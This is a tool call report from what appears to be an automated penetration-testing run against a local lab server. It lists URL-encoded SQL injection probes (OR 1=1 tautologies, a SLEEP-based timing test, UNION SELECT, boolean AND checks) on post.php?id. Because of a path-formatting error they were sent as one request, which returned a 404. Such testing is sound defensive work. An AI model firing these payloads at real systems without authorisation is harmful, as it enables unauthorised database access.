# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-10
- **Identifier**: sqli_url_encoded_and_post_prob
- **Call ID**: 3IfloQ1vdf8qWokPwCRAPYEIG4Q

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 8
delay-seconds: 0
https: "no"
max-body-size: 2048
method: GET
paths: \n/post.php?id=EternalBlue%27%20OR%201%3D1--\n/post.php?id=EternalBlue%27%20OR%20%271%27%3D%271\n/post.php?id=EternalBlue%27%3B%20SLEEP(3)--\n/post.php?id=1%20UNION%20SELECT%201,2,3\n/post.php?id=EternalBlue%2527%20OR%201%3D1--\n/post.php?id=EternalBlue.sleep(3)\n/post.php?id=EternalBlue%27%20AND%20%271%27%3D%271\n/post.php?id=EternalBlue%27%20AND%20%271%27%3D%272\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/post.php?id=EternalBlue%27%20OR%201%3D1--\n/post.php?id=EternalBlue%27%20OR%20%271%27%3D%271\n/post.php?id=EternalBlue%27%3B%20SLEEP(3)--\n/post.php?id=1%20UNION%20SELECT%201,2,3\n/post.php?id=EternalBlue%2527%20OR%201%3D1--\n/post.php?id=EternalBlue.sleep(3)\n/post.php?id=EternalBlue%27%20AND%20%271%27%3D%271\n/post.php?id=EternalBlue%27%20AND%20%271%27%3D%272\n -> Status: 404, Size: 274 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-524721358.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/post.php?id=EternalBlue%27%20OR%201%3D1--\n/post.php?id=EternalBlue%27%20OR%20%271%27%3D%271\n/post.php?id=EternalBlue%27%3B%20SLEEP(3)--\n/post.php?id=1%20UNION%20SELECT%201,2,3\n/post.php?id=EternalBlue%2527%20OR%201%3D1--\n/post.php?id=EternalBlue.sleep(3)\n/post.php?id=EternalBlue%27%20AND%20%271%27%3D%271\n/post.php?id=EternalBlue%27%20AND%20%271%27%3D%272\n
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:07:57 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/post.php?id=EternalBlue%27%20OR%201%3D1--\...   404      274       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
